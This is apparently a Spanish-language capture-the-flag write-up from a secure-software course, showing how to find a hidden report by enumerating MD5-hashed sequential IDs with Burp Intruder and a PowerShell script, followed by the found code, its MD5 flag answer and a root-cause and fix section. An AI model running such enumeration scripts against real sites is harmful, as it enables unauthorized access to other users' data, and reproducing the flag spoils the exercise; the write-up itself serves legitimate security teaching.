# Módulo 2 · Objetivo 6 — Laboratorio "Apagar la IA"

## Objetivo
Hay que encontrar un código de **16 dígitos** que está en un archivo HTML del sitio. Te dan acceso a 2 archivos, pero el código no está en ninguno. Una vez encontrado, se envía el **MD5** del código al juez.

## Pasos

**1. Reconocimiento.**
La raíz (`/`) es un listado "Mis reportes" con los **2 archivos** que te dieron, cada uno en `/codes/<hash>/`. Cada reporte es un HTML con una lista de números de **8–9 dígitos**. El código que buscamos es de **16 dígitos**, así que está en **otro** reporte, no en esos dos.

**2. La clave: los nombres de carpeta son MD5 del número de reporte.**
Los `<hash>` no son aleatorios. Probando, `md5("9912")` = `0e1422ea79781ee046484893ce0010c4`, que es justo uno de los dos archivos que me dieron. O sea, cada reporte vive en `/codes/md5(<numero>)/`. Además los números no arrancan en 1 (0, 1, 2, 3, 100 dan 404), sino que están alrededor de 10000.

**3. Explotación: enumerar reportes.**
La idea es generar `md5(n)` para un rango de `n`, pedir `/codes/md5(n)/` y quedarse con el reporte que tenga un número de **16 dígitos**. Lo hice de dos formas:

- **Con Burp Suite:** Intruder con payload tipo *Numbers* y un *Payload processing → Hash → MD5* (así Burp hashea cada número antes de mandarlo al path). En vez de Grep, usé **Auto-pause** con la regex `\b\d{16}\b`: el ataque se frena solo cuando una respuesta trae un número de 16 dígitos.

![Burp Intruder con Auto-pause activado sobre la regex de 16 dígitos](images/apagar-ia-01-burp-autopause.png)

- **Con un script (más rápido):** el mismo recorrido pero en paralelo, buscando el 16 dígitos con regex. Script de PowerShell usado:

```powershell
Add-Type -AssemblyName System.Net.Http

$base = "https://chl-49b9680e-c81e-4203-b31f-5c112d32e6f3-apagar-ia.softwareseguro.com.ar"

function Get-Md5Hex([string]$s){
    $m = [System.Security.Cryptography.MD5]::Create()
    try { -join ($m.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($s)) | ForEach-Object { $_.ToString('x2') }) }
    finally { $m.Dispose() }
}

$client = [System.Net.Http.HttpClient]::new()
$client.Timeout = [TimeSpan]::FromSeconds(15)

$from = 0; $to = 20000; $batch = 40
$code = $null; $reporte = $null

for($i=$from; $i -le $to -and -not $code; $i += $batch){
    $tasks = @(); $ns = @()
    for($j=$i; $j -lt ($i+$batch) -and $j -le $to; $j++){
        $hash = Get-Md5Hex ([string]$j)
        $url  = "$base/codes/$hash/"
        $ns  += $j
        $tasks += $client.GetAsync($url)
    }
    [System.Threading.Tasks.Task]::WaitAll($tasks)
    for($k=0; $k -lt $tasks.Count; $k++){
        $r = $tasks[$k].Result
        if([int]$r.StatusCode -eq 200){
            $html = $r.Content.ReadAsStringAsync().Result
            $m = [regex]::Match($html, '\b\d{16}\b')
            if($m.Success){ $code = $m.Value; $reporte = $ns[$k]; break }
        }
    }
    Write-Host ("escaneado hasta {0}" -f ([math]::Min($i+$batch-1,$to)))
}

if($code){
    Write-Host ("Reporte: {0}" -f $reporte)
    Write-Host ("Codigo (16 digitos): {0}" -f $code)
    Write-Host ("MD5 (enviar al juez): {0}" -f (Get-Md5Hex $code))
}
```

**4. Resultado.**
Ambas vías dieron lo mismo: el reporte **11520** (`/codes/md5(11520)/`) contiene el código de 16 dígitos.

![Salida del script: reporte 11520, código y su MD5](images/apagar-ia-02-script.png)

- **Reporte:** 11520
- **Código (16 dígitos):** `5524663362514956`
- **Código del desafío (MD5 del código):** `a8e0e8ff02dde0f62fdf4de5142d7de0`

## Causa raíz y mitigación
| | |
|---|---|
| **Causa** | Los recursos (reportes) se sirven en rutas "secretas" que en realidad son el MD5 de un id secuencial → adivinables. Es **seguridad por oscuridad** + enumeración: conociendo el patrón, se accede a todos los reportes sin autorización. |
| **Fix** | No apoyar el control de acceso en que la URL sea "difícil de adivinar": usar ids no predecibles **y** validar en el server que el usuario tenga permiso sobre cada reporte. Sumar rate limiting para frenar la enumeración. |
